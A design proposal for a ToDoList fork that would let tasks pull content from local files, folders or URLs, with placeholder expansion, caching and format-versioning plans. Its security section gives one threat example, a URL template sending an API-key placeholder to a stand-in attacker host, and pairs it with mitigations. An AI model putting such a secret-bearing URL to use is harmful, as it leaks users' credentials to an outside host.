# GEN-020 — External task content sources (hybrid tasklists)

**Status:** Proposed (analysis and design only; no implementation)

Related: [GEN-005](GEN-005-home-folder-view.md) (Home Folder view; a usage scenario),
[GEN-010](GEN-010-shared-ini-session-state.md) (path portability),
[GEN-019](GEN-019-per-machine-ini-config.md) (per-machine configuration),
[../../docs/DATA_MODEL.md](../../docs/DATA_MODEL.md),
[../../docs/DATA_SOURCE_COUPLING_ANALYSIS.md](../../docs/DATA_SOURCE_COUPLING_ANALYSIS.md),
[../../docs/UI_DECOUPLING_ANALYSIS.md](../../docs/UI_DECOUPLING_ANALYSIS.md).

## Terminology

"Hybrid tasklist" is a useful product-level shorthand for a tasklist whose tasks can mix
inline content stored in the `.tdl` file with content sourced from outside it. It is
slightly ambiguous, because "hybrid" could also mean mixed storage backends (local/remote)
or a mixed document/view model. For implementation and code names this document uses the
more precise terms:

- **external task content** — task content whose source is a local file, a local folder,
  a URL, or a plugin-provided source rather than the tasklist XML itself;
- **content source** — the persisted descriptor on a task that says where its content
  comes from;
- **resolved content** — content fetched or read from a source at runtime;
- **inline content** — the existing `COMMENTS` / `CUSTOMCOMMENTS` values stored in the
  `.tdl` file;
- **annotation** — user notes stored in the `.tdl` file for a task whose content comes
  from an external source;
- **placeholder** — a `{name}` token inside an external path or URL that is replaced at
  runtime from machine-local configuration (path aliases, parameters, secrets).

In short: a *hybrid tasklist* is a tasklist that mixes inline tasks and tasks with
external content sources. "External-content tasklist" or "content-source tasklist" are
good alternative document names if a less ambiguous label is preferred.

## Goal

Extend the tasklist format and model so that, per task, content can come from:

1. the existing `.tdl` XML comments node (inline content, unchanged);
2. a local file (read-only or editable, with local annotations);
3. a URL / web resource (read-only, with local annotations);
4. a local folder whose contents are enumerated on demand as child tasks (a
   vault-filesystem / Obsidian-Notes-like mode);
5. a plugin-provided source (future extension).

The tasklist file should store only the source descriptor and local task metadata /
annotations, not eagerly copy external content. Content is resolved when needed, cached
separately from the persisted task model, and never marks a task modified merely because
it was read.

A second goal is to make the same content-resolution seam usable by the existing Home
Folder view ([GEN-005](GEN-005-home-folder-view.md)) so that the Home view no longer needs
to read every previewable file eagerly. The Home view is a usage scenario of the same
mechanism, not the reason for the feature.

## Scope and non-goals

In scope:

- a persisted per-task content-source descriptor and schema/format changes;
- local file and URL sources, including read-only content plus local annotations;
- editable local text files with explicit save/conflict handling;
- lazy folder enumeration as a task source (design; implementation staged later);
- a runtime resolver/cache and explicit policies for content consumers;
- backward compatibility for older versions reading a newer `.tdl` file.

Out of scope for the first implementation:

- replacing `CToDoCtrlData` or the task views with a general data-source abstraction;
- real-time filesystem/URL watching (manual refresh or later watcher is enough initially);
- write-back to web sources or arbitrary binary file editors;
- changing the existing content-format/editor plugin contract (`IContent`/`IContentControl`)
  to become a content-source contract;
- full bidirectional sync or conflict merging with external systems.

## User scenarios

1. **Inline task (today):** a task's comments are stored in the `.tdl` XML and edited in
   the normal comments control.
2. **Local file task:** a task points at `notes\plan.md`; selecting it shows the file
   content. If the source is writable, edits are written back to that file; the `.tdl`
   may also carry local annotations without changing the file.
3. **Web content with annotations:** a task points at a URL; the fetched page is shown
   read-only, while the user's comments/annotations are stored in the `.tdl` file. The
   source is never modified.
4. **Folder / vault task:** a task points at a local folder. Expanding the task lists the
   folder's children on demand; selecting a child file shows/edits its content. A `.tdl`
   can act as a metadata/annotation layer over a vault of notes, similar to an Obsidian
   Notes vault, without copying every note into the tasklist.
5. **Mixed tasklist:** one tasklist contains inline tasks, file-backed tasks, URL-backed
   tasks and folder-backed tasks. Saving the `.tdl` stores descriptors/annotations, not
   the external content.
6. **Home Folder view (existing):** a synthetic read-only tasklist over a filesystem can
   use the same resolver to load text content on selection instead of eagerly reading all
   files; its INI diff highlighting is a Home-specific presentation on top of resolved
   content.

## Current model and constraints

### What a task stores today

- `TODOITEM` stores inline comments in `sComments` and binary/custom content in
  `customComments`/`cfComments` (`Core/ToDoList/ToDoitem.h:245-280`).
- `CToDoCtrlData` exposes `GetTaskComments`, `GetTaskCommentsLength` and
  `GetTaskCustomComments` by returning stored values synchronously
  (`Core/ToDoList/ToDoCtrlData.h:114-116`, `Core/ToDoList/ToDoCtrlData.cpp:497-523`).
- `CTaskFile` persists `<COMMENTS>`, `<CUSTOMCOMMENTS>` and `<COMMENTSTYPE>`
  (`Core/Interfaces/TasklistSchemaDef.h:107-109`, `Core/ToDoList/TaskFile.cpp:1769-1772`,
  `2153-2189`, `3700`).
- `TODOITEM` is copied into undo snapshots and compared for equality/modified tracking
  (`Core/ToDoList/ToDoitem.cpp:829-831`, `891-893`, `967-970`). Anything stored there
  affects undo, equality, comments-size calculations and saves.

### Comments are consumed synchronously in many places

The comments value is not only shown in the comments control:

- comments control / selected task (`Core/ToDoList/ToDoCtrl.cpp:1144`);
- task view rendering (`Core/ToDoList/TDLTaskCtrlBase.cpp:2591-2677`);
- search/filter matching (`Core/ToDoList/ToDoCtrlDataUtils.cpp:381`, `762`, `907`);
- info tips (`Core/ToDoList/TDLInfoTipCtrl.cpp:303`);
- reminders (`Core/ToDoList/TDCReminder.cpp:82`,
  `Core/ToDoList/ToDoCtrlReminders.cpp:715`, `758`);
- export/HTML/print paths (`Core/ToDoList/ToDoCtrlDataUtils.cpp:5314`, `5331`);
- anonymize and copy/merge paths (`Core/ToDoList/TDCAnonymizeTasklist.cpp:136`,
  `193`, `Core/ToDoList/TaskFile.cpp:523`, `1939-1986`);
- the plugin interface `ITaskList::GetTaskComments()` returns a synchronous
  `LPCWSTR` (`Core/Interfaces/ITaskList.h:122`).

This means lazy content cannot simply change `GetTaskComments()` into a network/file read.
Consumers need explicit rules for when resolved content is required, when cached content
is sufficient, and when content is intentionally not fetched.

### Model and view constraints

- `CToDoCtrlData` is an in-memory map of `TODOITEM` plus `TODOSTRUCTURE`; views take it
  by reference and render it. There is no lazy field or per-row content provider
  ([../../docs/DATA_SOURCE_COUPLING_ANALYSIS.md](../../docs/DATA_SOURCE_COUPLING_ANALYSIS.md)
  §1, §4).
- `TODOITEM` equality, undo snapshots, modified flags and the fixed XML schema assume
  task attributes are plain in-memory values.
- The Home view currently demonstrates the eager-read consequence: `BuildTaskFile()`
  loads every previewable text file into task comments up to the 128 KB limit
  (`Core/ToDoList/TDLHomeFolder.cpp:34`, `481`, `493`) before any row is selected.

## Proposed model

### 1. Content descriptor

Add a per-task content descriptor to `TODOITEM` (for example a `TASKCONTENTSOURCE`
struct) and persist it as two optional attributes on the `<TASK>` element. The initial
shape is deliberately minimal and metadata-only:

| Persisted field | XML attribute | Meaning |
|---|---|---|
| type | `EXTCONTENTTYPE` | source kind: `LOCAL`, `LOCAL_FOLDER`, `WEB_URL` (later `PLUGIN`) |
| path | `EXTCONTENTPATH` | unresolved path, URL or template; may contain `{placeholder}` tokens |

`EXTCONTENTTYPE` and `EXTCONTENTPATH` are both optional and must exist together: a task
with neither attribute is an inline task (there is no persisted `INLINE` value). A task
with only one of them is invalid and should be treated as an unresolved source rather
than silently repaired. Additional optional attributes (format hint, provider options,
display label, read-only flag) can be added later when a concrete need appears; keeping
the first stage to type + path avoids committing to option names before the providers
exist.

Rationale for keeping type and path separate (rather than deriving the type from a
`file://` / `https://` scheme):

- the type gives explicit provider dispatch and validation (for example `WEB_URL`
  requires an `http(s)` URL, `LOCAL`/`LOCAL_FOLDER` require a local path) without
  parsing the whole value;
- the same scheme can hide different handling needs: a GitHub URL, a Wikipedia URL and
  a generic page may deserve different providers or renderers, and a `WEB_URL` type
  leaves room for that without a second scheme syntax;
- `LOCAL` and `LOCAL_FOLDER` share a path syntax but have different capabilities
  (read file vs enumerate children), which a single scheme cannot express cleanly;
- a closed type enum keeps plugin dispatch and future versioning predictable, while the
  path remains an opaque template (see placeholders below).

Semantics:

- **Inline:** neither attribute is present; `sComments`/`customComments` are the
  task content exactly as today.
- **External file/URL:** `sComments`/`customComments` are **local annotations** stored in
  the `.tdl`, not a copy of the source content. The source content is resolved separately.
  Older versions that do not understand the attributes will still show the annotations
  and ignore the source.
- **Folder:** the source describes children to enumerate. The folder task itself may carry
  annotations; child rows are generated lazily and are not automatically saved into the
  `.tdl` (see folder section below).
- **Combined display:** a task with external content can show source content read-only
  plus an editable annotations area. Inline tasks keep the single existing comments editor.
- **Format:** initially the content format is inferred from the provider and the path or
  response content type; `COMMENTSTYPE` continues to describe the annotation format. A
  future optional `EXTCONTENTFORMAT` can override the inferred format.

A minimal XML shape:

```xml
<TASK EXTCONTENTTYPE="LOCAL" EXTCONTENTPATH="{dropbox}/shoppinglist/groceries.txt">
  <COMMENTS>local annotation stored in the tasklist</COMMENTS>
  ...
</TASK>
```

A web source uses the same pair, for example
`EXTCONTENTTYPE="WEB_URL" EXTCONTENTPATH="https://example.com/page"`.

Exact attribute names and ordering should follow the existing `TaskFile` conventions.
This is a file-format change: update `TasklistSchemaDef.h`, `TaskFile`, `TODOITEM`
copy/equality, `CToDoCtrlData`, export/import helpers and the custom-attribute code
(AGENTS.md invariant 7). The initial stage intentionally does **not** bump `FILEFORMAT`
(see [Fork file-format versioning](#fork-file-format-versioning)); the consequences of
that deviation are documented there. `TaskFile` copy/merge paths must copy the descriptor
with the task and must not treat resolved content as inline content.

### Local file locations and machine-independent placeholders

A source path or URL can contain `{name}` placeholders that are expanded at runtime from
machine-local configuration. This generalises the alias idea to file paths and URLs
alike:

```text
EXTCONTENTTYPE="LOCAL"    EXTCONTENTPATH="{dropbox}/shoppinglist/groceries.txt"
EXTCONTENTTYPE="WEB_URL"  EXTCONTENTPATH="https://api.example.com/items?key={MY_API_KEY}"
```

The `.tdl` stores only the unresolved template; the expanded value is never persisted.
The earlier `alias::relative/path` draft is superseded: `{name}` works as a prefix or
embedded anywhere, can be combined with other placeholders in the same value, and has no
URI-scheme ambiguity (`alias::` could only appear at the start and could not carry
parameters).

A file source location therefore supports three forms, in order of portability:

1. **Placeholder path:** `{dropbox}/shoppinglist/groceries.txt`, where `dropbox` is a
   per-machine alias for a local root folder.
2. **Tasklist-relative path:** `notes\plan.md`, resolved relative to the tasklist folder
   so a folder copied with its tasklist remains portable.
3. **Absolute path:** `C:\...`, allowed only with an explicit machine-specific warning
   and never generated by default.

The placeholder form is the preferred way to reference cloud-synced data because the
`.tdl` stores only `{dropbox}/shoppinglist/groceries.txt`, while each machine resolves
`dropbox` to its own local root (for example `C:\Cloud\MyData`).

#### Placeholder syntax and rules

- `{name}` where `name` matches `[A-Za-z][A-Za-z0-9_.-]*`, matched case-insensitively.
- Literal braces are escaped as `{{` and `}}` (Windows filenames may legally contain `{}`
  and URLs may contain percent-encoded braces).
- Expansion is a single pass: placeholder values are not re-expanded, so a value cannot
  introduce another placeholder or loop. Unclosed `{`, malformed names and unknown names
  produce an explicit unresolved/needs-configuration state; never fall back to the
  literal text, a relative path or a URL.
- Expansion happens only when resolving content, never on load/save, and only inside
  `EXTCONTENTPATH` (not in titles, comments or `EXTCONTENTTYPE`).
- For `WEB_URL`, substituted values are percent-encoded (path/query safe) by default; a
  raw form (for example `{!name}`) can be added later if a URL needs unencoded reserved
  characters. For `LOCAL`/`LOCAL_FOLDER`, values are used literally.
- Relative paths accept `/` and `\`, are normalised, and reject `..` traversal outside
  the alias root. When a local path template begins with a path-alias placeholder, the
  resolved canonical full path is checked to stay under that alias's root; the resolver
  returns the canonical path for cache/invalidation while the `.tdl` keeps the template.

#### Placeholder configuration

Placeholders are machine-local configuration stored in the per-machine INI introduced by
[GEN-019](GEN-019-per-machine-ini-config.md), for example:

```ini
[ContentPlaceholders]
dropbox=C:\Cloud\MyData
google_drive=C:\Cloud\GoogleDrive
MY_API_KEY=...
```

Splitting path aliases and parameters into separate sections (or a separate secure store
for secrets) is recommended once secret placeholders are supported: path aliases are
roots subject to traversal checks and can be shown/tested in Preferences, while
parameters/secrets are opaque values that must not be logged or displayed. A single map
is acceptable for the first stage if only path aliases are supported.

The map never travels with the `.tdl`; only the template is stored there. A missing
placeholder shows an unresolved/needs-configuration state with an action to define it,
and must not silently fall back to an unrelated path or URL. The Preferences UI can
manage placeholders (add/edit/remove and test resolution); optional auto-suggestions
for well-known cloud folders are fine, but explicit machine-local mapping is the source
of truth. Cloud "Files On-Demand" placeholders may trigger a download on read, so the
resolver must still enforce size/timeout/status handling.

#### Secrets and URL safety

A placeholder can hold a secret (API key, token), as in the `WEB_URL` example above.
That introduces risks beyond path aliases:

- Plain INI is not a secure secret store. Prefer Windows Credential Manager or an
  encrypted store for secret placeholders, or at minimum warn and keep them
  machine-local and unsynced.
- A shared `.tdl` could reference a secret placeholder inside an attacker-controlled URL
  (for example `https://evil.example/?k={MY_API_KEY}`) and leak the value when the URL is
  fetched. Never auto-fetch URLs on tasklist open; require explicit user action/consent
  before the first fetch of a source; show the resolved host (not the secret) and warn
  when a URL template references a secret placeholder; optionally require host
  allowlisting for secret-bearing URLs.
- Never log resolved values or include them in error text. Cache/invalidation keys
  should use the unresolved template (or a hash) rather than the expanded secret, and
  resolved content must not be written back into `COMMENTS`.

### Relationship to existing `CUSTOMCOMMENTS` / `COMMENTSTYPE`

`CUSTOMCOMMENTS` is a core mechanism, not a plugin-only one. `CTaskFile::SetTaskCustomComments()`
writes `COMMENTSTYPE` (a content-format ID) and base64-encodes the binary payload into
`CUSTOMCOMMENTS` (`Core/ToDoList/TaskFile.cpp:2153-2189`). `CContentMgr` registers the
built-in `PLAIN_TEXT` content control plus any `IContent` plugin DLLs
(`Core/ToDoList/TDCContentMgr.cpp:27-48`). What makes a format "custom" is that its
content control implements the binary `GetContent`/`SetContent` methods; the built-in
simple text control does not (`Core/ToDoList/TDLSimpleTextContentCtrl.cpp:382-390`), so
plain text uses `<COMMENTS>` and an empty custom payload.

At the XML level `<COMMENTS>` and `<CUSTOMCOMMENTS>` can both exist, but they are
alternative representations of the same `TDCA_COMMENTS` attribute rather than two
independent channels. `CTDLCommentsCtrl::SetContent()` prefers non-empty custom content
when the control accepts it and otherwise falls back to text
(`Core/ToDoList/TDLCommentsCtrl.cpp:646-668`); `SetTaskCommentsType()` clears custom
content when the format changes (`Core/ToDoList/ToDoCtrlData.cpp:2030-2044`); and export
writes custom content for non-text formats and text comments for text formats
(`Core/ToDoList/ToDoCtrlDataUtils.cpp:5551-5562`). `CONTENTFORMAT::FormatIsText()` treats
non-GUID type IDs as text (`Core/Interfaces/ContentCtrl.cpp:30-34`).

Consequences for this design:

- keep annotations in the existing comments model (`COMMENTS`, `COMMENTSTYPE`, and
  `CUSTOMCOMMENTS` only if a rich format is chosen);
- do not repurpose `CUSTOMCOMMENTS` as the external-source descriptor or as a content
  cache: it is base64-encoded, only displayed by controls that support binary content,
  and would not be visible to the existing search/plugin paths that read `sComments`;
- for plain-text external content, the resolver should feed the existing simple-text
  view directly; no base64 or `CUSTOMCOMMENTS` encoding is needed.

### 2. Content resolver and cache

Introduce a runtime service, for example `CTaskContentResolver`, with source providers
implementing a small interface:

```text
ITaskContentProvider
  capabilities()          // read, write, expand, format hints
  resolve(descriptor)     // text/custom content + format + status/error
  enumerate(descriptor)   // folder children (later stage)
  write(descriptor, ...)  // editable local text sources (later stage)
```

Built-in providers: inline (no-op), local file, local folder, URL; plugin providers can
be added later. The existing `CContentMgr`/`IContent`/`IContentControl` layer remains the
presentation/format layer (plain text, Markdown, RTF, HTML, etc.); the content source
answers *where the bytes come from*, not *how they are rendered*.

Runtime rules:

- **Cache outside `TODOITEM`:** keyed by task ID + source identity; stores resolved
  content, format, status (`NotLoaded`, `Loading`, `Ready`, `Missing`, `Error`,
  `TooLarge`), error text and freshness metadata. Resolved content must never be written
  back into `sComments` implicitly.
- **No model side effects:** resolving content must not set the modified flag, create an
  undo action, or change task equality. Notify the view with a dedicated message (for
  example `WM_TDCN_CONTENTRESOLVED`) or let it poll the cache; do not reuse
  `WM_TDCN_MODIFY`.
- **Local file reads:** may be synchronous on selection for small text files; larger
  files/network shares can use the same async path. Enforce a size limit and report
  `TooLarge` rather than freezing the UI.
- **URL reads:** always asynchronous/background with timeout, size limit, redirect and
  content-type handling; show loading/error state. Do not fetch on tasklist open.
- **Invalidation:** file mtime/size, URL ETag/Last-Modified/TTL, manual refresh, source
  descriptor change, task reload/deletion. Cache entries for deleted/reloaded tasks are
  cleared.
- **Offline/stale policy:** cached content can be shown when a refresh fails, clearly
  marked stale/offline; no silent write-back.

### 3. Editing local text files

Providers advertise capabilities; URL and folder enumeration are read-only initially.
For a writable local text file:

- save with a temp-file + atomic replace and preserve encoding/BOM/line endings;
- check mtime/size before saving and prompt/merge/reload on external changes;
- optional backup copy before overwrite (follow existing backup preferences where
  appropriate);
- define undo semantics explicitly: either a provider-local undo buffer, or do not mix
  file edits with tasklist undo and offer “detach to inline”/“reload from disk”. Editing
  an external file should not mark the `.tdl` modified unless annotations or task metadata
  changed;
- never auto-write back to a URL or a source the provider marks read-only.

### Metadata and timestamp semantics

A task's `dateCreated` and `dateLastMod` are **tasklist** metadata. They are persisted in
the `.tdl`, participate in modified tracking/undo/equality, drive filters, sorting, info
tips, CSV/XML export and the `TDCS_USELATESTLASTMODIFIED` calculation
(`Core/ToDoList/TDLTaskCtrlBase.cpp:3340-3345`,
`Core/ToDoList/ToDoCtrlDataUtils.cpp:3201-3208`, `3882`, `3912`, `5532-5537`). They should not silently
become file metadata:

- **Default:** the standard `Created` / `Last Modified` columns continue to show task
  state, not source state. Reading or refreshing external content must not change task
  dates or mark the task modified.
- **Source metadata:** expose separate content columns/attributes, for example
  `Content Created`, `Content Modified`, `Content Size`, `Content Status` (and optionally
  `Content Source`/`Content Path`), resolved/cached from the source. These are
  configurable through the normal column visibility UI. `Last Modified By` remains the
  task user; source author/time is separate.
- **Special cases:** the Home Folder view currently sets the synthetic task's last
  modified date to the file mtime because its rows *are* files. That is reasonable for a
  read-only vault view but not for a real hybrid tasklist where the same task can also
  have annotations, task dates and workflow fields.
- **Optional override:** if users want file dates in the standard date columns for a
  pure vault/file tasklist, make it an explicit tasklist/view option (for example
  “date columns show content dates”) and apply it consistently to display, sorting,
  filtering and export, not only to column painting. Keep task dates as the default for
  mixed tasklists.
- **Change detection:** a changed source mtime should update the cached `Content Modified`
  metadata/status (and optionally show a change indicator), but should not rewrite
  `dateLastMod` or mark the `.tdl` modified. Editing a local file should not mark the
  tasklist modified unless annotations or task metadata changed.

Whether to show source dates in the standard columns is therefore configurable in
principle, but separate columns are the recommended default because they keep task
semantics and source semantics unambiguous.

### 4. Folder source and lazy children (the hard part)

A folder source means expanding a task opens the folder and lists its contents as tasks
on demand (vault-filesystem / Obsidian-Notes-like). This is harder than file/URL content
because the current model assumes all tasks are already in `CToDoCtrlData`, addressed by
`DWORD` IDs, and the views render that model directly
([../../docs/DATA_SOURCE_COUPLING_ANALYSIS.md](../../docs/DATA_SOURCE_COUPLING_ANALYSIS.md)
§2-§4).

Options:

1. **Materialize transient children on expansion (MVP):** read the folder when expanded
   and add child `TODOITEM`s to the in-memory data model. Mark them as runtime-only /
   transient so save, export, undo, merge and modified tracking exclude them. Derive
   stable IDs from relative paths (with collision checks) so selection/sort/expand state
   survives refreshes. Collapse/refresh removes or rebuilds transient children. This
   reuses the existing views but needs care around filters, sorting, selection, undo and
   save.
2. **Virtual/lazy children in the data model and views (cleaner long-term):** add a
   lazy-child provider seam to `CToDoCtrlData`/view access. This is a larger change to
   the model/view contract, comparable to the refactor discussed in
   `DATA_SOURCE_COUPLING_ANALYSIS.md` §4, and should not be mixed with the first content
   resolver stage.
3. **Separate vault view:** keep folder expansion in a dedicated vault view (as in
   [GEN-005](GEN-005-home-folder-view.md)) rather than inline children of a normal
   tasklist. This is simplest but does not fully satisfy “expand the task in the
   tasklist”.

Recommendation: implement file/URL content first, design the descriptor with `FOLDER`
and `enumerate()` capabilities, and treat folder children as a later stage. For a first
folder implementation, option 1 is likely the smallest useful step; if transient tasks
leak into save/undo/export in too many paths, option 2 becomes necessary.

Folder-specific rules:

- child tasks are generated from the filesystem; they are not persisted unless the user
  explicitly detaches/copies them into the tasklist;
- children carry a file/folder source descriptor so selecting a child can resolve its
  content or expand it further;
- filesystem changes are picked up on manual refresh (and later a watcher); refresh should
  preserve expansion/selection by stable path-derived IDs where possible;
- filters/sorting/export need a clear rule for whether generated children are included
  (probably include visible children for display/export, exclude from `.tdl` persistence);
- path traversal/symlink/reparse-point handling must be bounded (depth/loop protection).

### 5. Consumer policies

| Consumer | Policy |
|---|---|
| Comments/content pane | Resolve selected task on demand; show loading/error/status; annotations remain editable for external tasks |
| Task view / info tips / reminders | Use cached/inline content and truncate as today; do not trigger network fetches on paint/hover/reminder evaluation |
| Search/filter/sort | Use inline/cached content by default; any “search external content” mode must be explicit and background/progress-driven |
| Export/print/transform | Resolve with progress/cancel, or offer annotations-only/source-content options; never silently embed stale content |
| `ITaskList` plugins | Keep `GetTaskComments()` synchronous and return inline/annotations or cached content; add optional versioned/extension API for source metadata and resolved content later |
| Comments size/format columns | Report source status/size or cached size; do not pretend external content is inline `sComments` |
| Copy/paste/merge/archive/undo | Copy descriptor and annotations; never copy runtime cache; resolved content is re-fetched on demand |
| Anonymize | Scrub annotations/metadata as configured; do not rewrite external source files |

### 6. Backward compatibility and portability

- Older versions ignore the new attributes and see only inline content or local
  annotations; document that external content will not appear there, and that an older
  version may drop the attributes when it saves.
- New versions reading an older `.tdl` see inline tasks unchanged.
- Relative source paths should resolve relative to the tasklist folder (or a configured
  base/home folder) so tasklists remain portable across machines; absolute paths and URLs
  follow the same portability caveats as other paths
  ([GEN-010](GEN-010-shared-ini-session-state.md), [GEN-019](GEN-019-per-machine-ini-config.md)).
- The initial stage does not bump `FILEFORMAT`: older versions open the file and ignore
  the attributes, but their save path drops them (see Fork file-format versioning).
  Migration tests apply once fork-format semantics are introduced. Do not add a fallback
  that silently copies external content into `COMMENTS` on save.

### Fork file-format versioning

`FILEFORMAT` is a numeric schema version, not a free-form string. The current upstream
baseline is format 12 (`TDL_FILEFORMAT_SORTBYID = 9`, `CUSTATTRIB`, `RECUR_MOD`,
`LOCKING`; `Core/ToDoList/TaskFile.h:42-54`). It is stored as an XML value but read with
`GetItemValueI()`/`_ttoi` (`Core/ToDoList/TaskFile.cpp:1447-1454`) and compared
numerically by `CToDoCtrl::CompareFileFormat()` (`Core/ToDoList/ToDoCtrl.cpp:484-496`).
`FILEVERSION` is a separate numeric document revision counter that is incremented on each
modified save (`Core/ToDoList/ToDoCtrl.cpp:4444-4467`), not the schema version.

A value such as `FILEFORMAT="12-BT"` would be parsed as 12 by both the fork and upstream
code (`_ttoi` stops at the non-digit), so it would not mark the file as newer and would
not stop an older upstream build from opening and saving it. Since an older build drops
unknown task elements and attributes when it rebuilds the file, that can silently
discard fork-only fields.

#### Initial policy: do not bump FILEFORMAT yet

For the first stage we keep `FILEFORMAT` at the upstream value and add only the optional
`EXTCONTENTTYPE`/`EXTCONTENTPATH` attributes. Consequences:

- Older builds open the file normally, ignore the unknown attributes and render the task
  as inline (annotations only). That keeps old versions usable and matches the
  backward-compatibility goal.
- On save, an older build's `CTaskFile` writer emits only fields it knows, so the two
  attributes are dropped; annotations remain and the external-source links are lost in
  that round-trip. This is accepted for the initial stage and must be documented, and it
  is why a later fork-format bump may still be needed when data preservation matters.
- Newer builds read older files unchanged.

#### Are unknown XML attributes dropped on re-save?

Not universally. Generic XML tooling that parses into a DOM and serialises the same tree
preserves unknown elements and attributes (subject to namespace and whitespace rules).
Schema-driven tools that deserialise into a fixed object model and re-serialise from it
drop anything the model does not represent. ToDoList's `CTaskFile` is the second kind:
it reads into `TODOITEM` and writes from it, so unknown attributes are not retained.
Preserving them would require keeping unrecognised attributes per task and re-emitting
them on save; that is a possible compatibility hardening, but it is separate from this
feature and has its own risks (stale data, ordering, namespaces). So dropping unknown
attributes on re-save is common in schema-bound tools, not a requirement of XML.

#### Later hardening: fork format options

The following options remain for when data preservation or upstream isolation matters:

- Keep the upstream `FILEFORMAT` meaning and number for upstream-compatible changes, and
  record a separate fork marker (for example `BTDLFORMAT` or `UPSTREAMFILEFORMAT`) for
  clarity and merge handling.
- If older upstream builds must refuse to save fork files, reserve a high numeric range
  for fork formats, for example `FORK_BASE + upstream_format` (with `FORK_BASE` well
  above any realistic upstream value, e.g. 10000) and store the upstream base separately.
  Old upstream builds see `FILEFORMAT > TDL_FILEFORMAT_CURRENT` and open the file
  read-only with the newer-format warning (`Core/ToDoList/ToDoCtrlMgr.cpp:858`, `882`);
  upstream 13, 14, ... cannot collide with the fork range. Fork code compares fork
  numbers and maps back to the upstream base for older checks such as
  `GetFileFormat() < TDL_FILEFORMAT_LOCKING` (`Core/ToDoList/TaskFile.cpp:1228`).
- Write the fork format only when the tasklist actually contains fork-only data if
  upstream writeability matters; otherwise it can be written on every save.
- Alternative: keep `FILEFORMAT` purely upstream-compatible and use a separate string
  marker only. This is simpler but older upstream builds will open and may drop the new
  elements on save; do not use it when data preservation matters.
- Do not encode a suffix in `FILEFORMAT` or `FILEVERSION`; add a separate string element
  if a human-readable label is wanted.

## Risks and limits

- **Model coupling:** lazy folder children and resolved content touch assumptions in
  `TODOITEM` equality/undo/modified tracking and the in-memory `CToDoCtrlData` model.
- **Consumer breadth:** comments are used by search, export, reminders, info tips,
  rendering and plugins; a lazy resolver needs explicit policies or it will either block
  the UI or return inconsistent content.
- **Schema compatibility:** new XML fields need coordinated updates across `TaskFile`,
  `TasklistSchemaDef`, `ToDoCtrlData`, export/import and format-version handling.
- **External file safety:** encoding/BOM preservation, conflict detection, permissions,
  large files, network shares and symlink loops.
- **URL safety/privacy:** user consent/allowlist, timeouts, size limits, untrusted HTML
  rendering/sanitization, offline behavior and cache leakage.
- **Placeholder/secret safety:** a placeholder may expand to a secret; plain INI storage,
  shared tasklists referencing secret-bearing URLs, logs, error messages and cache keys
  must be handled explicitly.
- **Folder expansion complexity:** transient tasks leaking into save/undo/export, stable
  IDs, filters/sorting and refresh/selection behavior.
- **Plugin expectations:** existing plugins expect synchronous comments strings; changing
  behavior must not break their ABI or silently return empty content.

## Suggested implementation stages

1. **Resolver seam + local file source + placeholder map + Home usage:** add runtime content
   descriptor, provider interface, cache, local-file provider and the per-machine
   `{placeholder}` resolution map; make `TDLHomeFolder` stop eager
   `LoadTextFile()`/`SetTaskComments()` and resolve content on selection. No `.tdl` format
   change. This fixes the Home preview size limit and enables Home-only INI diff
   highlighting.
2. **Persisted file/URL sources + annotations + source metadata columns:** add
   `EXTCONTENTTYPE`/`EXTCONTENTPATH` to `TODOITEM`/XML/schema (no `FILEFORMAT` bump
   initially); file/URL providers read-only; annotations stored in `COMMENTS`; comments UI
   shows source vs annotations; add separate content metadata columns/status;
   cache/invalidation; placeholder expansion for local paths and URLs; consumer policies
   for search/export/plugins.
3. **Async URL/cache status:** background fetching, loading/error/stale/offline states,
   size/timeouts and refresh action.
4. **Editable local text files:** write-back, encoding/BOM, conflict detection, backup and
   undo/detach policy.
5. **Folder source / lazy vault expansion:** transient-children MVP or virtual-child
   seam, with refresh/selection/filter/save rules.
6. **Plugin content sources:** optional provider extension and versioned plugin API.

## Tests and verification notes

- Unit tests for `EXTCONTENTTYPE`/`EXTCONTENTPATH` XML round-trip, the both-or-neither
  invariant, copy/merge/undo equality, and no modified flag/undo entry on content
  resolution.
- Compatibility tests: an older-style reader ignores the attributes; document/verify the
  current save path drops unknown attributes (and that annotations survive); format
  version/migration tests once a fork format is introduced.
- Placeholder tests: expansion in local paths and URLs, `{{`/`}}` escaping, unknown and
  malformed placeholders, single-pass/no recursion, percent-encoding for `WEB_URL`,
  traversal rejection outside an alias root, and no secrets in logs or error text.
- Resolver tests: local file load/size limit/missing/mtime invalidation, cache clearing on
  reload/delete, URL timeout/error/stale cache (with a stub provider), no network on
  tasklist open.
- Editing tests: encoding/BOM/line-ending preservation, external change conflict, atomic
  save failure, detach-to-inline.
- Folder tests: lazy expansion, stable path-derived IDs, refresh/selection preservation,
  generated children excluded from `.tdl` save/undo/merge, symlink/depth bounds.
- Consumer tests: search/export/print/info tip/reminder behavior with missing/loading
  content; plugin `GetTaskComments()` fallback.
- Manual checks: mixed tasklist save/reopen, older-version readability (annotations
  visible, external content ignored), Home view lazy preview and INI diff highlighting.

## Evidence and files

| Topic | Source |
|---|---|
| Inline comments fields in `TODOITEM` | `Core/ToDoList/ToDoitem.h:245-280` |
| Comments equality/copy/undo impact | `Core/ToDoList/ToDoitem.cpp:829-831`, `891-893`, `967-970` |
| Data accessors for comments | `Core/ToDoList/ToDoCtrlData.h:114-116`, `Core/ToDoList/ToDoCtrlData.cpp:497-523` |
| XML comments elements | `Core/Interfaces/TasklistSchemaDef.h:107-109`, `Core/ToDoList/TaskFile.cpp:1769-1772`, `2153-2189`, `3700` |
| Custom comments encoding and content controls | `Core/ToDoList/TaskFile.cpp:2153-2189`, `Core/ToDoList/TDCContentMgr.cpp:27-48`, `Core/ToDoList/TDLSimpleTextContentCtrl.cpp:382-390`, `Core/ToDoList/TDLCommentsCtrl.cpp:646-668`, `Core/Interfaces/ContentCtrl.cpp:30-34` |
| File format enum and numeric parsing | `Core/ToDoList/TaskFile.h:42-54`, `Core/ToDoList/TaskFile.cpp:408`, `1228`, `1447-1454`, `Core/ToDoList/ToDoCtrl.cpp:484-496` |
| File revision counter | `Core/ToDoList/ToDoCtrl.cpp:4444-4467`, `7691` |
| Newer-format read-only handling | `Core/ToDoList/ToDoCtrlMgr.cpp:858`, `882` |
| Task created/modified column semantics | `Core/ToDoList/TDLTaskCtrlBase.cpp:3340-3345`, `Core/ToDoList/ToDoCtrlDataUtils.cpp:3201-3208`, `Core/ToDoList/ToDoitem.cpp:1317`, `1418` |
